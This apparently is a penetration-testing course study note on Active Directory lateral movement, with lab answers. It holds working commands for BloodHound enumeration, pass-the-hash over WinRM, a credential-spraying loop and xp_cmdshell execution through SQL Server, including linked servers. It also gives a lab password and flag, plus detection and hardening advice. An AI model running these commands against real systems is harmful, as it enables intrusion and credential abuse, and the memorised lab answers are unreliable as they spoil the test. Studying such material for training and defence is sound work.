---
tags:
  - cpts
  - active-directory
  - lateral-movement
  - bloodhound
  - winrm
  - mssql
  - privilege-escalation
date: "2026-08-14"
status: complete
difficulty: advanced
---

# 🔐 Privileged Access & Lateral Movement

> [!ABSTRACT] Overview
> Privileged Access represents the **lateral movement and privilege expansion phase** following initial domain compromise. After achieving DCSync capabilities and extracting domain credentials, the next step is identifying and exploiting **remote access rights** across the enterprise. This module covers BloodHound enumeration for privileged access, WinRM/PSRemote exploitation, and SQL Server administrative access abuse.

> [!INFO] Attack Chain Progression
> ```text
> ACL Enumeration → ACL Abuse → DCSync → Privileged Access → Full Infrastructure Control
>   (Discovery)    (Exploit)   (Extract)   (Lateral Move)     (Domain Domination)
> ```

---

## 🧠 Privileged Access Concepts

> [!CHECK] Types of Remote Access Rights
> | **Access Type** | **Protocol/Port** | **BloodHound Edge** | **Capabilities** |
> |---|---|---|---|
> | **WinRM/PSRemote** | 5985 (HTTP) / 5986 (HTTPS) | `:CanPSRemote` | PowerShell remoting, command execution. |
> | **RDP Access** | 3389 (TCP) | `:CanRDP` | Interactive desktop sessions. |
> | **SQL Server Admin** | 1433 (TCP) | Manual / `:SQLAdmin` | Command execution via `xp_cmdshell`, data access. |
> | **Local Admin** | Various (SMB, WMI, etc.) | `:AdminTo` | Full local system control, credential extraction (LSASS/SAM). |
> | **DCOM Execution** | 135 (TCP) + Dynamic | `:ExecuteDCOM` | Remote execution via Distributed Component Object Model. |

> [!ATTENTION] Why Privileged Access Matters
> 1. **Lateral Movement:** Access additional systems in the domain.
> 2. **Credential Harvesting:** Extract credentials from new systems (e.g., LSASS dumps).
> 3. **Persistence:** Establish multiple access points across the infrastructure.
> 4. **Data Exfiltration:** Access sensitive data on file shares and databases.
> 5. **Attack Path Expansion:** Find additional privilege escalation opportunities (e.g., Unconstrained Delegation).

---

## 🩸 BloodHound for Privileged Access Enumeration

### SharpHound Data Collection

> [!EXAMPLE] Complete Domain Enumeration
> ```powershell
> # Navigate to tools directory and run SharpHound
> cd C:\Tools\
> .\SharpHound.exe -c All --zipfilename PrivAccess_Enum
> ```
> *Ensure you include `PSRemote`, `RDP`, `LocalAdmin`, and `DCOM` in your collection methods.*

### Cypher Queries for Privileged Access

> [!EXAMPLE] WinRM/PSRemote Access Enumeration
> ```cypher
> // Find users with PSRemote rights to computers
> MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) 
> MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) 
> RETURN p2
> ```

> [!EXAMPLE] RDP & Local Admin Rights
> ```cypher
> // Find users with RDP access to computers
> MATCH p=(u:User)-[:CanRDP]->(c:Computer) RETURN p
> 
> // Find users with local admin rights
> MATCH p=(u:User)-[:AdminTo]->(c:Computer) RETURN p
> ```

> [!EXAMPLE] DCOM & High-Value Targets
> ```cypher
> // Find users with DCOM execution capabilities
> MATCH p=(u:User)-[:ExecuteDCOM]->(c:Computer) RETURN p
> 
> // Find all paths to high-value targets
> MATCH p=shortestPath((u:User)-[*1..]->(c:Computer {highvalue:true})) RETURN p
> ```

---

## 💻 WinRM/PSRemote Exploitation

> [!INFO] WinRM Architecture
> - **Protocol:** WS-Management (Web Services for Management).
> - **Ports:** 5985 (HTTP), 5986 (HTTPS).
> - **Authentication:** Kerberos, NTLM, Basic, Certificate.
> - **Security Context:** Commands run in the security context of the authenticated user (Network Logon Type 3, which triggers the **Double Hop Problem**).

### Exploitation Methods

> [!EXAMPLE] Native PowerShell Remoting
> ```powershell
> # Test WinRM connectivity
> Test-WsMan -ComputerName "target-computer"
> 
> # Establish interactive PSRemote session
> $cred = Get-Credential
> Enter-PSSession -ComputerName "target-computer" -Credential $cred
> 
> # Execute commands remotely (Non-interactive)
> Invoke-Command -ComputerName "target-computer" -Credential $cred -ScriptBlock {hostname; whoami}
> ```

> [!EXAMPLE] Evil-WinRM (Linux / Pass-the-Hash)
> ```bash
> # Connect with cleartext password
> evil-winrm -i 172.16.5.5 -u username -p password
> 
> # Connect with NTLM hash (Pass-the-Hash)
> evil-winrm -i 172.16.5.5 -u administrator -H 88ad09182de639ccc6579eb0849751cf
> ```

> [!EXAMPLE] Credential Spraying via WinRM
> ```powershell
> $computers = @("host1", "host2", "host3")
> $cred = Get-Credential
> 
> foreach ($computer in $computers) {
>     try {
>         Invoke-Command -ComputerName $computer -Credential $cred -ScriptBlock {hostname} -ErrorAction Stop
>         Write-Host "Success: $computer" -ForegroundColor Green
>     } catch {
>         Write-Host "Failed: $computer" -ForegroundColor Red
>     }
> }
> ```

---

## 🗃️ SQL Server Administrative Access

> [!ATTENTION] SQL Server Privilege Escalation
> If a domain user is a member of the `sysadmin` role on a SQL Server, they can execute OS-level commands via the `xp_cmdshell` extended stored procedure. This effectively grants **SYSTEM-level access** to the underlying database server.

### Enumeration & Exploitation via Impacket

> [!EXAMPLE] Connecting with mssqlclient.py
> ```bash
> # Connect with Windows authentication
> mssqlclient.py DOMAIN/USERNAME@SQL_SERVER_IP -windows-auth
> 
> # Connect with SQL authentication (sa account)
> mssqlclient.py sa@SQL_SERVER_IP
> 
> # Connect with Pass-the-Hash
> mssqlclient.py DOMAIN/USERNAME@SQL_SERVER_IP -windows-auth -hashes LM:NTLM
> ```

> [!EXAMPLE] Basic SQL Enumeration
> ```sql
> -- Check current user and role
> SELECT SYSTEM_USER;
> SELECT IS_SRVROLEMEMBER('sysadmin');
> 
> -- Enumerate databases
> SELECT name FROM sys.databases;
> 
> -- Enumerate linked servers (Pivoting opportunities)
> EXEC sp_linkedservers;
> ```

### Command Execution via xp_cmdshell

> [!EXAMPLE] Enabling and Using xp_cmdshell
> ```sql
> -- Impacket mssqlclient.py has a built-in command to enable this:
> SQL> enable_xp_cmdshell
> 
> -- Alternatively, enable manually:
> sp_configure 'show advanced options', 1; RECONFIGURE;
> sp_configure 'xp_cmdshell', 1; RECONFIGURE;
> 
> -- Execute system commands
> SQL> xp_cmdshell whoami
> SQL> xp_cmdshell ipconfig /all
> SQL> xp_cmdshell type C:\Users\damundsen\Desktop\flag.txt
> ```

> [!EXAMPLE] Advanced SQL Exploitation (Linked Servers)
> ```sql
> -- Execute commands on a linked server
> EXEC ('xp_cmdshell ''whoami''') AT [LinkedServerName];
> 
> -- Double-hop through multiple linked servers
> EXEC ('EXEC (''xp_cmdshell ''''whoami''''''') AT [SecondServer]') AT [FirstServer];
> ```

---

## 🎯 HTB Academy Lab Solutions

> [!SUCCESS] Question 1: CanPSRemote Rights
> **Question:** "What other user in the domain has CanPSRemote rights to a host?"
> 
> **Solution:**
> 1. Run `SharpHound.exe -c All` and import the ZIP into BloodHound.
> 2. Execute the Cypher query:
>    ```cypher
>    MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) 
>    MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) 
>    RETURN p2
>    ```
> 3. The graph reveals the user with the edge.
> **✅ Answer:** `bdavis`

> [!SUCCESS] Question 2: WinRM Target Host
> **Question:** "What host can this user access via WinRM? (just the computer name)"
> 
> **Solution:**
> Examine the BloodHound graph from Question 1. The `:CanPSRemote` edge from `bdavis` points to the Domain Controller.
> **✅ Answer:** `ACADEMY-EA-DC01`

> [!SUCCESS] Question 3: SQL Server Flag Retrieval
> **Question:** "Leverage SQLAdmin rights to authenticate to the ACADEMY-EA-DB01 host (172.16.5.150). Submit the contents of the flag at C:\Users\damundsen\Desktop\flag.txt."
> 
> **Step 1: Connect to SQL Server**
> ```bash
> mssqlclient.py INLANEFREIGHT/DAMUNDSEN@172.16.5.150 -windows-auth
> # Password: SQL1234!
> ```
> 
> **Step 2: Enable xp_cmdshell & Read Flag**
> ```sql
> SQL> enable_xp_cmdshell
> SQL> xp_cmdshell type C:\\Users\\damundsen\\Desktop\\flag.txt
> ```
> **Output:** `1m_the_sQl_@dm1n_n0w!`
> **✅ Answer:** `1m_the_sQl_@dm1n_n0w!`

---

## 🛡️ Detection and Defensive Measures

### WinRM/PSRemote Detection

> [!CHECK] Event Monitoring & Logging
> **Key Event IDs:**
> - **4624 (Type 3):** Network logon (WinRM). Look for `Process Name: C:\Windows\System32\svchost.exe` and `wsman` in the logs.
> - **4625:** Failed logon attempts.
> - **PowerShell Script Block Logging (Event ID 4104):** Captures the exact commands executed via `Invoke-Command`.
> 
> **Defensive Actions:**
> - Restrict WinRM access via Windows Firewall to specific management subnets/Jump Hosts.
> - Enforce JEA (Just Enough Administration) to limit what commands can be run via PSRemote.

### SQL Server Security Hardening

> [!CHECK] SQL Server Hardening
> - **Disable xp_cmdshell:** It should be disabled by default. If not needed, ensure it stays off.
>   ```sql
>   sp_configure 'xp_cmdshell', 0; RECONFIGURE;
>   ```
> - **Principle of Least Privilege:** Never map domain user groups (like `Domain Admins`) to the SQL `sysadmin` role unless strictly required. Use contained database users or specific service accounts.
> - **Audit Linked Servers:** Regularly review linked servers and restrict RPC/RPC Out capabilities to prevent lateral movement.

---

## 🚀 Advanced Privileged Access Techniques

> [!EXAMPLE] Advanced BloodHound Cypher Queries
> ```cypher
> // Find shortest paths from owned users to Domain Admins
> MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@DOMAIN.COM"}))
> RETURN p
> 
> // Find computers where Domain Users have local admin (Massive Lateral Movement)
> MATCH p=(g:Group {name:"DOMAIN USERS@DOMAIN.COM"})-[:AdminTo]->(c:Computer)
> RETURN p
> 
> // Find kerberoastable users with local admin rights
> MATCH p=(u:User {hasspn:true})-[:AdminTo]->(c:Computer)
> RETURN p
> ```

> [!INFO] Cross-Platform Attack Chaining
> - **Linux to Windows Pivoting:** Use `mssqlclient.py` to gain a shell on a DB server, then use that shell to run `SharpHound.exe` or pivot via `chisel` to internal subnets.
> - **Pass-the-Hash via WMI/DCOM:** If WinRM (5985) is blocked, fallback to `wmiexec.py` or `dcomexec.py` using Impacket, which utilize port 135 and dynamic RPC ports.

---

## 📊 Key Takeaways

> [!TLDR] Summary of Mastery
> **Technical Mastery Achieved:**
> 1. **BloodHound Proficiency:** Advanced Cypher queries for privilege discovery (`CanPSRemote`, `AdminTo`).
> 2. **WinRM Exploitation:** Native PowerShell remoting and Linux `Evil-WinRM` (Pass-the-Hash).
> 3. **SQL Server Compromise:** Complete administrative access via `xp_cmdshell` and Linked Servers.
> 4. **Lateral Movement:** Systematic approach to expanding domain access without triggering unnecessary alerts.
> 
> **Attack Chain Mastery:**
> ```text
> Credential Extraction → Privilege Mapping → Lateral Movement → Data Exfiltration
>    (DCSync Results)     (BloodHound)      (WinRM/SQL)       (Flag Capture)
> ```
> 
> **Defensive Insights:**
> - **Monitoring:** WinRM (Event 4624 Type 3), SQL Server (`xp_cmdshell` execution), and privileged account activity.
> - **Preventive:** Service hardening, disabling `xp_cmdshell`, restricting WinRM via Firewall/JEA.
> - **Network Segmentation:** Database servers and Domain Controllers should not be directly accessible from standard user workstations.
> 
> **🔑 Final Thought:** Complete lateral movement and privilege expansion mastery achieved - from domain compromise through privileged access discovery to multi-service exploitation - representing advanced Active Directory penetration testing capabilities for enterprise environments!